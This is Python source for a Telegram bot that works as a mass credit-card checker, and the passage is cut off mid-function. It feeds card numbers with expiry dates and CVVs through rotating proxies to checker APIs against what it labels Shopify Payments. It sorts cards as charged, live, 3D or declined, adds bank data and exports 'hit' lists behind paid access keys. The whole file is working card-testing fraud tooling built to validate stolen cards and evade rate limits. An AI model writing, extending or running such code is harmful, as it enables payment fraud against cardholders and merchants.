# main.py — FUN BOT (v11, speed-tuned for 12 CPU / 96 GB / 3 API keys)
# Render ready. Python 3.12 recommended (`.python-version` = 3.12.7)
# requirements.txt:
#   aiogram==3.13.1
#   aiohttp==3.10.10
#   aiohttp-socks>=0.8.0

import asyncio
import aiohttp
import json
import os
import random
import re
import string
import time
import logging
from datetime import datetime
from pathlib import Path

from aiogram import Bot, Dispatcher, Router, F
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)
from aiogram.filters import Command
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiohttp import web

try:
    from aiohttp_socks import ProxyConnector
    SOCKS_AVAILABLE = True
except ImportError:
    ProxyConnector = None
    SOCKS_AVAILABLE = False

# ═══════════════════════════════════════════════════════════════
# CONFIG — tuned for 12 CPU / 96 GB / multiple APIs
# ═══════════════════════════════════════════════════════════════
logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("funbot")

BOT_TOKEN       = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_ID        = int(os.environ.get("ADMIN_ID", "8919487892"))
PORT            = int(os.environ.get("PORT", "8080"))
API_TIMEOUT     = int(os.environ.get("API_TIMEOUT", "45"))      # was 60

# Concurrency — way up for 12 CPU
CONCURRENCY        = int(os.environ.get("CONCURRENCY", "150"))       # was 60
RETRY_CONCURRENCY  = int(os.environ.get("RETRY_CONCURRENCY", "100"))  # was 50
API_CONCURRENT     = int(os.environ.get("API_CONCURRENT", "50"))      # max per API key

# Retry budget — much tighter
MAX_ROUNDS        = int(os.environ.get("MAX_ROUNDS", "10"))      # was 50
MAX_ATTEMPTS      = int(os.environ.get("MAX_ATTEMPTS", "6"))     # was 15
STUCK_THRESHOLD   = int(os.environ.get("STUCK_THRESHOLD", "4"))  # identical responses = stuck
RETRY_DELAY       = float(os.environ.get("RETRY_DELAY", "0.2"))  # was 0.3
MAX_SESSION_SEC   = int(os.environ.get("MAX_SESSION_SEC", "1800"))  # was 3600
BAD_API_ERROR_RATE = float(os.environ.get("BAD_API_ERROR_RATE", "0.95"))

PROXY_TIMEOUT   = float(os.environ.get("PROXY_TIMEOUT", "10"))
PROXY_HQ_MS     = float(os.environ.get("PROXY_HQ_MS", "6.0"))
PROXY_CONSEC_ERROR_LIMIT = int(os.environ.get("PROXY_CONSEC_ERROR_LIMIT", "10"))

BIN_LOOKUP_TIMEOUT = float(os.environ.get("BIN_LOOKUP_TIMEOUT", "3.0"))
BIN_COOLDOWN       = float(os.environ.get("BIN_COOLDOWN", "60.0"))

DATA_DIR = Path("data"); DATA_DIR.mkdir(exist_ok=True)
STATE_FILE = DATA_DIR / "state.json"
BIN_CACHE_FILE = DATA_DIR / "bin_cache.json"

# ═══════════════════════════════════════════════════════════════
# STATE
# ═══════════════════════════════════════════════════════════════
DEFAULT_STATE = {
    "keys": {},
    "apis": [],
    "proxies": [],
    "alive_proxies": [],
    "welcome_image": None,
    "admin_gc": None,
    "users": {},
    "proxy_stats": {},
    "user_stats": {},
}

def load_state():
    if STATE_FILE.exists():
        try:
            s = json.loads(STATE_FILE.read_text())
            for k, v in DEFAULT_STATE.items():
                s.setdefault(k, v)
            return s
        except Exception:
            log.exception("state load failed")
    return json.loads(json.dumps(DEFAULT_STATE))

def save_state():
    try:
        STATE_FILE.write_text(json.dumps(STATE, indent=2))
    except Exception:
        log.exception("state save failed")

STATE = load_state()
SESSIONS = {}
API_STATS = {}    # endpoint -> {cooldown_until, calls, errors}
API_SEMS = {}     # endpoint -> Semaphore
LAST_SESSIONS = {}  # uid -> {files, hits, stats}

def load_bin_cache():
    if BIN_CACHE_FILE.exists():
        try:
            return json.loads(BIN_CACHE_FILE.read_text())
        except Exception:
            pass
    return {}

def save_bin_cache():
    try:
        BIN_CACHE_FILE.write_text(json.dumps(BIN_CACHE, indent=2))
    except Exception:
        pass

BIN_CACHE = load_bin_cache()
BIN_LAST_429 = 0.0

# ═══════════════════════════════════════════════════════════════
# HELPERS
# ═══════════════════════════════════════════════════════════════
CARD_RE = re.compile(r"^(\d{15,16})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$")

def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID

def has_access(uid: int) -> bool:
    if is_admin(uid): return True
    return bool(STATE["users"].get(str(uid), {}).get("access"))

def gen_key() -> str:
    return "FUN-BOT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def gen_session_id() -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def normalize_card(line: str) -> str | None:
    line = line.strip().replace(" ", "")
    m = CARD_RE.match(line)
    if not m: return None
    cc, mm, yy, cvv = m.groups()
    if len(mm) == 1: mm = "0" + mm
    if len(yy) == 4: yy = yy[-2:]
    return f"{cc}|{mm}|{yy}|{cvv}"

def card_hash_index(card: str, n: int) -> int:
    """Stable hash → index. Same card → same index always."""
    if n <= 0: return 0
    h = hash(card) if not isinstance(hash(card), int) else hash(card)
    return abs(h) % n

# ═══════════════════════════════════════════════════════════════
# PRICE PARSING
# ═══════════════════════════════════════════════════════════════
PRICE_RE = re.compile(r'^\s*(\?|[\d.,]+)\s*([A-Z]{3})?\s*$', re.I)

def extract_price_currency(price_raw, currency_raw):
    p = str(price_raw or "").strip()
    c = str(currency_raw or "").strip().upper()
    if not p or p.lower() in ("none", "null", "n/a"): return "?", c
    m = PRICE_RE.match(p)
    if m:
        val, cur = m.groups()
        if cur and not c: c = cur.upper()
        if val == "?": return "?", c
        if re.search(r'\d', val): return val.strip(".,"), c
        return "?", c
    digit_match = re.search(r'[\d.,]+', p)
    if digit_match and re.search(r'\d', digit_match.group(0)):
        cur_match = re.search(r'[A-Z]{3}', p.upper())
        if cur_match and not c: c = cur_match.group(0)
        return digit_match.group(0).strip(".,"), c
    return "?", c

def price_is_resolved(price_val: str) -> bool:
    if not price_val: return False
    p = str(price_val).strip()
    if p in ("?", "", "None", "null", "n/a", "N/A"): return False
    if not re.search(r'\d', p): return False
    try:
        if float(p.replace(",", "")) == 0.0: return False
    except (ValueError, TypeError):
        return False
    return True

# ═══════════════════════════════════════════════════════════════
# PROXY PARSING / VALIDATION
# ═══════════════════════════════════════════════════════════════
PROXY_CHECK_URLS = [
    "https://api.ipify.org?format=json",
    "https://httpbin.org/ip",
    "https://ifconfig.me/all.json",
]

def parse_proxy(raw: str):
    raw = raw.strip()
    if not raw: return None, False
    scheme = "http"
    if "://" in raw: scheme, raw = raw.split("://", 1)
    is_socks = scheme in ("socks4", "socks5", "socks5h")
    if "@" in raw: return f"{scheme}://{raw}", is_socks
    parts = raw.split(":")
    if len(parts) == 2: return f"{scheme}://{parts[0]}:{parts[1]}", is_socks
    if len(parts) == 4: return f"{scheme}://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}", is_socks
    return None, False

def proxy_url(raw: str) -> str | None:
    u, _ = parse_proxy(raw)
    return u

def proxy_display(raw: str) -> str:
    raw = raw.strip()
    if "://" in raw: raw = raw.split("://", 1)[1]
    if "@" in raw: raw = raw.rsplit("@", 1)[1]
    return raw.split(":")[0]

async def check_egress() -> bool:
    async with aiohttp.ClientSession() as s:
        for url in PROXY_CHECK_URLS:
            try:
                async with s.get(url, timeout=aiohttp.ClientTimeout(total=10)) as r:
                    if r.status == 200: return True
            except Exception:
                continue
    return False

async def validate_proxy(raw: str) -> dict | None:
    pu, is_socks = parse_proxy(raw)
    if not pu: return None
    if is_socks and not SOCKS_AVAILABLE: return None
    for attempt in range(2):
        t0 = time.time()
        ok = False
        for url in PROXY_CHECK_URLS:
            try:
                if is_socks:
                    connector = ProxyConnector.from_url(pu)
                    async with aiohttp.ClientSession(connector=connector) as s:
                        async with s.get(url, timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
                            if r.status == 200 and time.time() - t0 <= PROXY_HQ_MS:
                                ok = True; break
                else:
                    async with aiohttp.ClientSession() as s:
                        async with s.get(url, proxy=pu, timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
                            if r.status == 200 and time.time() - t0 <= PROXY_HQ_MS:
                                ok = True; break
            except Exception:
                continue
        if not ok: return None
    return {"proxy": raw, "time": round(time.time() - t0, 2)}

async def check_proxies_batch(raw_list: list[str]) -> dict:
    alive, dead, bad_format = [], [], []
    sem = asyncio.Semaphore(30)
    async def one(p):
        async with sem:
            if not proxy_url(p): bad_format.append(p); return
            r = await validate_proxy(p)
            if r: alive.append(p)
            else: dead.append(p)
    await asyncio.gather(*[one(p) for p in raw_list], return_exceptions=True)
    return {"alive": alive, "dead": dead, "bad_format": bad_format}

# ═══════════════════════════════════════════════════════════════
# PROXY QUALITY
# ═══════════════════════════════════════════════════════════════
def update_proxy_stat(proxy: str, result: dict):
    if not proxy: return
    stats = STATE["proxy_stats"].setdefault(proxy, {
        "total": 0, "unknown": 0, "error": 0, "good": 0, "consec_error": 0,
    })
    stats["total"] += 1
    if result.get("error") or result.get("category") == "ERROR":
        stats["error"] += 1
        stats["consec_error"] = stats.get("consec_error", 0) + 1
    elif not price_is_resolved(result.get("price")):
        stats["unknown"] += 1
        stats["consec_error"] = 0
    else:
        stats["good"] += 1
        stats["consec_error"] = 0

def pick_proxy(proxy_list: list[str], exclude: str | None = None) -> str | None:
    if not proxy_list: return None
    if len(proxy_list) == 1: return proxy_list[0]
    candidates = [p for p in proxy_list if p != exclude] if exclude else list(proxy_list)
    if not candidates: candidates = list(proxy_list)
    weights = []
    for p in candidates:
        stats = STATE["proxy_stats"].get(p, {})
        total = stats.get("total", 0)
        if total < 3:
            weights.append(1.0); continue
        good_rate = stats.get("good", 0) / total
        err_rate = stats.get("error", 0) / total
        w = 0.2 + good_rate * 1.8 - err_rate * 0.7
        weights.append(max(0.05, w))
    try:
        return random.choices(candidates, weights=weights, k=1)[0]
    except Exception:
        return random.choice(candidates)

def proxy_is_dead(proxy: str) -> str | None:
    stats = STATE["proxy_stats"].get(proxy)
    if not stats: return None
    if stats.get("consec_error", 0) >= PROXY_CONSEC_ERROR_LIMIT:
        return f"{stats['consec_error']} consecutive errors"
    return None

def purge_dead_proxies() -> list[tuple[str, str]]:
    alive = STATE.get("alive_proxies", [])
    removed = []
    for p in list(alive):
        reason = proxy_is_dead(p)
        if reason:
            alive.remove(p)
            removed.append((p, reason))
            log.info(f"PURGED dead proxy {proxy_display(p)} — {reason}")
    if removed: save_state()
    return removed

# ═══════════════════════════════════════════════════════════════
# BIN LOOKUP
# ═══════════════════════════════════════════════════════════════
async def lookup_bin(bin_num: str) -> dict:
    global BIN_LAST_429
    fallback = {"bank": "N/A", "brand": "N/A", "country": "N/A"}
    bin_num = (bin_num or "").strip()[:8]
    if len(bin_num) < 6: return fallback
    if bin_num in BIN_CACHE:
        c = BIN_CACHE[bin_num]
        return {"bank": c.get("bank", "N/A"), "brand": c.get("brand", "N/A"), "country": c.get("country", "N/A")}
    if time.time() - BIN_LAST_429 < BIN_COOLDOWN: return fallback
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(f"https://lookup.binlist.net/{bin_num}",
                             headers={"Accept-Version": "3"},
                             timeout=aiohttp.ClientTimeout(total=BIN_LOOKUP_TIMEOUT)) as r:
                if r.status == 200:
                    data = await r.json(content_type=None)
                    info = {
                        "bank": (data.get("bank") or {}).get("name") or "N/A",
                        "brand": data.get("scheme") or data.get("brand") or "N/A",
                        "country": (data.get("country") or {}).get("name") or "N/A",
                    }
                    BIN_CACHE[bin_num] = info
                    save_bin_cache()
                    return info
                elif r.status == 429:
                    BIN_LAST_429 = time.time(); return fallback
                elif r.status == 404:
                    BIN_CACHE[bin_num] = fallback; save_bin_cache(); return fallback
                return fallback
    except (asyncio.TimeoutError, Exception):
        return fallback

async def enrich_with_bin(r: dict) -> dict:
    bin_num = r.get("bin") or r["card"][:6]
    if not bin_num or len(bin_num) < 6: return r
    needs = (not r.get("bank") or r["bank"] == "N/A"
             or not r.get("brand") or r["brand"] == "N/A"
             or not r.get("country") or r["country"] == "N/A")
    if not needs: return r
    info = await lookup_bin(bin_num)
    if info["bank"] != "N/A": r["bank"] = info["bank"]
    if info["brand"] != "N/A": r["brand"] = info["brand"]
    if info["country"] != "N/A": r["country"] = info["country"]
    return r

# ═══════════════════════════════════════════════════════════════
# API RESPONSE PARSING
# ═══════════════════════════════════════════════════════════════
RESPONSE_KEYWORDS = {
    "ORDER_PLACED": "CHARGED", "ORDER_CONFIRMED": "CHARGED",
    "ORDER_SUCCESS": "CHARGED", "CHARGE_SUCCESS": "CHARGED",
    "INSUFFICIENT_FUNDS": "LIVE", "INSUFFICIENTFUNDS": "LIVE", "INSUFFICIENT": "LIVE",
    "OTP_REQUIRED": "3D", "3DS_REQUIRED": "3D", "3D_SECURE": "3D",
    "3DSECURE": "3D", "AUTHENTICATION_REQUIRED": "3D",
    "CARD_DECLINED": "DECLINED", "GENERIC_DECLINE": "DECLINED",
    "DO_NOT_HONOR": "DECLINED", "DECLINED": "DECLINED",
    "INVALID_CARD": "DECLINED", "EXPIRED_CARD": "DECLINED",
}

def scan_response_keyword(text: str) -> tuple[str, str]:
    up = (text or "").upper()
    for kw in sorted(RESPONSE_KEYWORDS.keys(), key=len, reverse=True):
        if kw in up: return kw, RESPONSE_KEYWORDS[kw]
    return "", ""

def find_ci_value(obj, keys: set, default=None):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k.lower() in keys and v not in (None, "", "None", "null"): return v
        for v in obj.values():
            if isinstance(v, (dict, list)):
                r = find_ci_value(v, keys, None)
                if r is not None: return r
    elif isinstance(obj, list):
        for item in obj:
            r = find_ci_value(item, keys, None)
            if r is not None: return r
    return default

def parse_response(data, card: str, proxy: str, elapsed: float) -> dict:
    base = {
        "card": card, "response": "", "price": "?", "currency": "",
        "gateway": "Shopify Payments", "bin": card[:6], "bank": "N/A",
        "brand": "N/A", "country": "N/A", "proxy": proxy,
        "time": round(elapsed, 2), "category": "ERROR", "error": True, "raw_debug": "",
    }
    if data is None: return base
    try: raw = json.dumps(data, ensure_ascii=False)
    except Exception: raw = str(data)
    base["raw_debug"] = raw[:300]

    resp_str, category = scan_response_keyword(raw)
    if not resp_str:
        v = find_ci_value(data, {"response", "result", "message", "msg", "res",
                                 "reason", "detail", "outcome", "state", "status"})
        if v and isinstance(v, (str, int)):
            resp_str = str(v)
            _, category = scan_response_keyword(resp_str)
            if not category: category = "DECLINED"

    err_v = find_ci_value(data, {"error", "err", "errors", "error_message", "error_msg"})
    if err_v and not resp_str:
        base["response"] = f"API_ERR: {str(err_v)[:80]}"
        base["category"] = "ERROR"; return base
    if not resp_str: return base

    price_v = find_ci_value(data, {"price", "amount", "amt", "cost", "value"})
    currency_v = find_ci_value(data, {"currency", "curr", "cur"})
    price, currency = extract_price_currency(price_v, currency_v)

    gateway = str(find_ci_value(
        data, {"gateway", "gate", "gtw", "gateway_name", "shop",
               "merchant", "site", "processor"}) or "Shopify Payments")

    bin_num  = str(find_ci_value(data, {"bin", "card_bin", "bin_number"}) or card[:6])
    bank     = str(find_ci_value(data, {"bank", "bank_name", "issuer"}) or "N/A")
    brand    = str(find_ci_value(data, {"brand", "card_brand", "level", "card_level", "scheme", "card_type"}) or "N/A")
    country  = str(find_ci_value(data, {"country", "card_country", "country_code", "iso"}) or "N/A")

    return {
        "card": card, "response": resp_str, "price": price, "currency": currency,
        "gateway": gateway, "bin": bin_num, "bank": bank, "brand": brand,
        "country": country, "proxy": proxy, "time": round(elapsed, 2),
        "category": category or "DECLINED", "error": False, "raw_debug": raw[:300],
    }

# ═══════════════════════════════════════════════════════════════
# API CALL — with per-API semaphore and round-robin assignment
# ═══════════════════════════════════════════════════════════════
def get_api_sem(endpoint: str) -> asyncio.Semaphore:
    if endpoint not in API_SEMS:
        API_SEMS[endpoint] = asyncio.Semaphore(API_CONCURRENT)
    return API_SEMS[endpoint]

def record_api_stat(endpoint: str, success: bool, rate_limited: bool = False):
    stats = API_STATS.setdefault(endpoint, {"calls": 0, "errors": 0, "429": 0})
    stats["calls"] += 1
    if not success: stats["errors"] += 1
    if rate_limited: stats["429"] += 1

async def call_api(http: aiohttp.ClientSession, card: str, proxy: str,
                    attempt_number: int = 1, session=None) -> dict | None:
    parts = card.split("|")
    if len(parts) != 4:
        return {"card": card, "response": "BAD_CARD", "price": "?", "currency": "",
                "gateway": "", "bin": "", "bank": "N/A", "brand": "N/A", "country": "N/A",
                "proxy": proxy, "time": 0, "category": "ERROR", "error": True, "raw_debug": ""}

    apis = list(STATE["apis"])
    if not apis:
        return {"card": card, "response": "NO_API", "price": "?", "currency": "",
                "gateway": "", "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
                "proxy": proxy, "time": 0, "category": "ERROR", "error": True, "raw_debug": ""}

    # Round-robin: card hash + attempt → different API each retry
    base_index = card_hash_index(card, len(apis))
    start_index = (base_index + (attempt_number - 1)) % len(apis)
    ordered_apis = apis[start_index:] + apis[:start_index]

    cc, mm, yy, cvv = parts
    t0 = time.time()

    for endpoint in ordered_apis:
        if session and session.get("cancel"):
            return None
        # Cooldown check
        st = API_STATS.get(endpoint)
        if st and time.time() < st.get("cooldown_until", 0):
            continue

        # Per-API concurrency gate
        try:
            async with get_api_sem(endpoint):
                base = endpoint.rstrip("/")
                url = f"{base}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
                try:
                    async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                        if r.status == 200:
                            record_api_stat(endpoint, True)
                            try: data = await r.json(content_type=None)
                            except Exception:
                                txt = await r.text()
                                resp_str, cat = scan_response_keyword(txt)
                                if resp_str:
                                    return {"card": card, "response": resp_str, "price": "?",
                                            "currency": "", "gateway": "Shopify Payments",
                                            "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
                                            "proxy": proxy, "time": round(time.time() - t0, 2),
                                            "category": cat, "error": False, "raw_debug": txt[:300]}
                                continue
                            return parse_response(data, card, proxy, time.time() - t0)
                        elif r.status == 429:
                            record_api_stat(endpoint, False, rate_limited=True)
                            API_STATS[endpoint] = API_STATS.get(endpoint, {})
                            API_STATS[endpoint]["cooldown_until"] = time.time() + 20
                            log.warning(f"API 429: {endpoint} — 20s cooldown")
                            continue
                        else:
                            record_api_stat(endpoint, False)
                            continue
                except asyncio.TimeoutError:
                    record_api_stat(endpoint, False)
                    continue
                except Exception as e:
                    record_api_stat(endpoint, False)
                    log.debug(f"api err {endpoint}: {e}")
                    continue
        except Exception:
            continue

    return {"card": card, "response": "API_ERROR", "price": "?", "currency": "",
            "gateway": "", "bin": card[:6], "bank": "N/A", "brand": "N/A", "country": "N/A",
            "proxy": proxy, "time": round(time.time() - t0, 2),
            "category": "ERROR", "error": True, "raw_debug": ""}

# ═══════════════════════════════════════════════════════════════
# RESOLUTION
# ═══════════════════════════════════════════════════════════════
def needs_retry(res: dict | None) -> bool:
    if not res: return True
    if res.get("error"): return True
    if res.get("category") == "ERROR": return True
    if not price_is_resolved(res.get("price", "?")): return True
    return False

def is_final(r: dict | None) -> bool:
    if not r: return False
    if not needs_retry(r): return True
    if r.get("attempts", 1) >= MAX_ATTEMPTS: return True
    if r.get("stuck"): return True  # explicitly marked stuck
    return False

def is_stuck_result(session: dict, card: str) -> bool:
    """True if the last STUCK_THRESHOLD responses are identical."""
    hist = session.get("card_history", {}).get(card, [])
    if len(hist) < STUCK_THRESHOLD: return False
    last_n = hist[-STUCK_THRESHOLD:]
    return all(h == last_n[0] for h in last_n)

# ═══════════════════════════════════════════════════════════════
# UI
# ═══════════════════════════════════════════════════════════════
def welcome_text() -> str:
    return (
        "FUN BOT\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "blazing speeds · smart retries · accuracy\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Dev → Not found"
    )

def welcome_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Profile", callback_data="menu_profile"),
         InlineKeyboardButton(text="Stats", callback_data="menu_stats"),
         InlineKeyboardButton(text="Commands", callback_data="menu_commands")],
        [InlineKeyboardButton(text="Pricing", callback_data="menu_pricing")],
        [InlineKeyboardButton(text="Dev", callback_data="menu_dev"),
         InlineKeyboardButton(text="Support", callback_data="menu_support")],
        [InlineKeyboardButton(text="Admin Panel", callback_data="admin_panel")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])

def _count_final(session: dict) -> dict:
    results = list(session.get("results", {}).values())
    return {
        "resolved": sum(1 for r in results if is_final(r)),
        "charged":  sum(1 for r in results if r.get("category") == "CHARGED" and is_final(r)),
        "live":     sum(1 for r in results if r.get("category") == "LIVE" and is_final(r)),
        "3d":       sum(1 for r in results if r.get("category") == "3D" and is_final(r)),
        "declined": sum(1 for r in results if r.get("category") == "DECLINED" and is_final(r)),
        "error":    sum(1 for r in results if r.get("category") == "ERROR" and is_final(r)),
    }

def status_text(session: dict, status: str = "Processing") -> str:
    total = len(session.get("cards", []))
    c = _count_final(session)
    resolved = c["resolved"]
    pct = int(resolved / total * 100) if total else 0
    elapsed = int(time.time() - session.get("start", time.time()))
    m_min, s_sec = divmod(elapsed, 60)

    filled = int(resolved / total * 20) if total else 0
    filled = max(0, min(20, filled))
    bar = "━" * filled + "░" * (20 - filled)

    eta = ""
    if status == "Processing" and resolved > 0 and elapsed > 0 and resolved < total:
        rate = resolved / elapsed
        if rate > 0:
            eta_sec = int((total - resolved) / rate)
            em, es = divmod(eta_sec, 60)
            eta = f" · ETA {em}m {es}s" if eta_sec >= 60 else f" · ETA {eta_sec}s"

    if status == "Processing":
        header = f"⚙ Processing · {pct}%"
    elif status == "Stopped":
        header = f"⚠ Stopped · {pct}%"
    else:
        header = f"✓ Completed · {pct}%"

    cat_line = f"💎 {c['charged']}  ✅ {c['live']}  ⛨ {c['3d']}  ❌ {c['declined']}"
    if c["error"] > 0:
        cat_line += f"  ⚠️ {c['error']}"

    return (
        f"{header}\n"
        f"{bar}\n"
        f"Resolved {resolved} / {total}\n"
        f"{cat_line}\n"
        f"{m_min}m {s_sec}s{eta}"
    )

def status_kb(session: dict) -> InlineKeyboardMarkup:
    c = _count_final(session)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"All ({c['resolved']})", callback_data="sess_all")],
        [InlineKeyboardButton(text=f"Charged ({c['charged']})", callback_data="sess_charged"),
         InlineKeyboardButton(text=f"Approved ({c['charged'] + c['live']})", callback_data="sess_approved")],
        [InlineKeyboardButton(text="Stop", callback_data="sess_stop")],
    ])

def card_status_text(r: dict) -> str:
    cat = r["category"]
    if cat == "CHARGED": head = "💎 Hit Detected"
    elif cat == "LIVE": head = "✅ Live Card"
    elif cat == "3D": head = "⛨ 3D Card"
    else: head = "❌ Declined"

    if r["price"] == "?" or not r["price"]: price_line = "N/A"
    elif r.get("currency"): price_line = f"${r['price']} {r['currency']}"
    else: price_line = f"${r['price']}"

    quote = (
        f"BIN: {r.get('bin') or 'N/A'}\n"
        f"Bank: {r.get('bank') or 'N/A'}\n"
        f"Brand: {r.get('brand') or 'N/A'}\n"
        f"Country: {r.get('country') or 'N/A'}\n"
        f"Time → {r.get('time', 0)}s | Proxy → {proxy_display(r.get('proxy', ''))}"
    )
    return (
        f"{head}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"Card → <code>{r['card']}</code>\n"
        f"Response → <b>{r['response']}</b>\n"
        f"Gateway → <b>{r['gateway']} • {price_line}</b>\n"
        f"<blockquote>{quote}</blockquote>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"By → Not found | Dev → Not found"
    )

def summary_text(session: dict, stopped: bool = False) -> str:
    c = _count_final(session)
    total = len(session.get("results", {}))
    elapsed = int(time.time() - session.get("start", time.time()))
    m, s = divmod(elapsed, 60)
    header = "⚠ Session Stopped" if stopped else "✓ Session Complete"
    lines = [
        header, "━━━━━━━━━━━━━━━━━━━━━",
        f"Cards → {total}",
        f"💎 Hit Detected → {c['charged']}",
        f"✅ Live Card → {c['live']}",
        f"⛨ 3D Card → {c['3d']}",
        f"❌ Declined → {c['declined']}",
    ]
    if c["error"] > 0:
        lines.append(f"⚠️ Errors → {c['error']}")
    lines.append("━━━━━━━━━━━━━━━━━━━━━")
    lines.append(f"Time → {m}m {s}s")
    return "\n".join(lines)

def proxy_report_text(alive: int, dead: int, ok: bool) -> str:
    action = "All healthy" if ok else "Some dead"
    return (
        f"Proxy Preflight\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>Alive → {alive}\nDead → {dead}\nAction → {action}</blockquote>"
    )

# ═══════════════════════════════════════════════════════════════
# SESSION FILES
# ═══════════════════════════════════════════════════════════════
def fmt_price_part(r: dict) -> str:
    price = str(r.get("price", "?") or "?").strip()
    cur = str(r.get("currency", "") or "").strip()
    if not price_is_resolved(price): return f"? {cur}".strip() if cur else "?"
    return f"{price} {cur}".strip()

def fmt_card_line(r: dict) -> str:
    card = r["card"]
    resp = r["response"] or "NO_RESPONSE"
    gateway = r["gateway"] or "Unknown"
    price_part = fmt_price_part(r)
    suffix = ""
    if needs_retry(r) and r.get("attempts", 1) > 1:
        suffix = f" (try {r['attempts']})"
    if r.get("stuck"):
        suffix += " [stuck]"
    return f"{card} → {resp} • {price_part} | Gtw: {gateway}{suffix}"

def build_session_file(session: dict) -> str:
    sid = session["sid"]
    results = list(session.get("results", {}).values())
    c = _count_final(session)
    stats = {
        "charged": c["charged"], "live": c["live"], "3d": c["3d"],
        "declined": c["declined"], "error": c["error"],
        "unresolved": sum(1 for r in results if needs_retry(r)),
        "retried": sum(1 for r in results if r.get("attempts", 1) > 1),
        "stuck": sum(1 for r in results if r.get("stuck")),
    }
    lines = [
        f"SESSION_{sid} CARDS",
        f"USER: Not found",
        f"STATS: {stats['charged']} charged, {stats['live']} live, "
        f"{stats['3d']} 3d, {stats['declined']} declined, {stats['error']} errors",
        f"RETRIED: {stats['retried']} | STUCK: {stats['stuck']} | UNRESOLVED: {stats['unresolved']}",
        "=" * 50, "",
    ]
    cats = [
        ("CHARGED",  "💎 HIT DETECTED",   "=" * 40),
        ("LIVE",     "✅ LIVE CARD",      "=" * 40),
        ("3D",       "⛨ 3D CARD",        "=" * 40),
        ("DECLINED", "❌ DECLINED CARDS", "=" * 40),
        ("ERROR",    "⚠️ ERRORS",         "=" * 40),
    ]
    for cat, header, sep in cats:
        group = [r for r in results if r.get("category") == cat]
        if not group: continue
        lines.append(header); lines.append(sep)
        for r in group: lines.append(fmt_card_line(r))
        lines.append("")
    return "\n".join(lines)

def build_sub_file(session: dict, cat: str) -> str:
    results = [r for r in session.get("results", {}).values() if r.get("category") == cat]
    return "\n".join(r["card"] for r in results) + ("\n" if results else "")

def save_last_session(session: dict):
    uid = session["user_id"]
    files = {
        f"SESSION_{session['sid']}_CARDS.txt": build_session_file(session),
        "Charged.txt": build_sub_file(session, "CHARGED"),
        "Insufficient.txt": build_sub_file(session, "LIVE"),
        "3D.txt": build_sub_file(session, "3D"),
        "Declined.txt": build_sub_file(session, "DECLINED"),
        "Errors.txt": build_sub_file(session, "ERROR"),
    }
    hits = [
        {"card": r["card"], "response": r["response"], "price": r["price"],
         "currency": r["currency"], "gateway": r["gateway"], "time": r.get("time", 0)}
        for r in session["results"].values()
        if r.get("category") == "CHARGED"
    ]
    LAST_SESSIONS[uid] = {
        "sid": session["sid"], "files": files, "hits": hits,
        "stats": _count_final(session), "total": len(session["results"]),
        "completed_at": time.time(),
    }

def update_user_stats(uid: int, session: dict):
    c = _count_final(session)
    stats = STATE["user_stats"].setdefault(str(uid), {
        "sessions": 0, "total_cards": 0, "total_hits": 0,
        "total_live": 0, "total_3d": 0, "best_session_hits": 0, "last_at": 0,
    })
    stats["sessions"] += 1
    stats["total_cards"] += len(session["results"])
    stats["total_hits"] += c["charged"]
    stats["total_live"] += c["live"]
    stats["total_3d"] += c["3d"]
    if c["charged"] > stats["best_session_hits"]:
        stats["best_session_hits"] = c["charged"]
    stats["last_at"] = int(time.time())
    save_state()

# ═══════════════════════════════════════════════════════════════
# CHECKER ENGINE — speed-tuned
# ═══════════════════════════════════════════════════════════════
async def process_one(http, session, card, sem, bot, chat_id, attempt_map, round_num):
    async with sem:
        if session.get("cancel"): return
        proxies = STATE.get("alive_proxies", [])
        if not proxies:
            session["cancel"] = True; return

        attempt_map[card] = attempt_map.get(card, 0) + 1
        attempt_num = attempt_map[card]

        prev = session["results"].get(card)
        last_proxy = prev.get("proxy") if prev else None
        proxy = pick_proxy(proxies, exclude=last_proxy)
        if not proxy: return

        r = await call_api(http, card, proxy, attempt_number=attempt_num, session=session)
        if not r: return
        r["attempts"] = attempt_num

        # Stuck detection: track response history
        hist = session["card_history"].setdefault(card, [])
        hist.append((r["response"], r["price"], r["category"]))
        if is_stuck_result(session, card):
            r["stuck"] = True
            log.debug(f"card {card[:6]}... stuck after {STUCK_THRESHOLD} identical responses")

        session["results"][card] = r
        update_proxy_stat(proxy, r)

        if session.get("cancel"): return

        # Status update — throttled
        now = time.time()
        if now - session.get("last_update", 0) > 2:  # faster updates
            session["last_update"] = now
            text = status_text(session, "Processing")
            if session.get("last_text") != text:
                session["last_text"] = text
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=session["status_msg_id"],
                        text=text, reply_markup=status_kb(session),
                        parse_mode=ParseMode.HTML,
                    )
                except Exception:
                    pass

        # Notify on hits
        if r["category"] in ("CHARGED", "LIVE", "3D") and r.get("price") != "?":
            if session.get("cancel"): return
            try:
                r = await enrich_with_bin(r)
                session["results"][card] = r
                msg = await bot.send_message(
                    chat_id=chat_id, text=card_status_text(r),
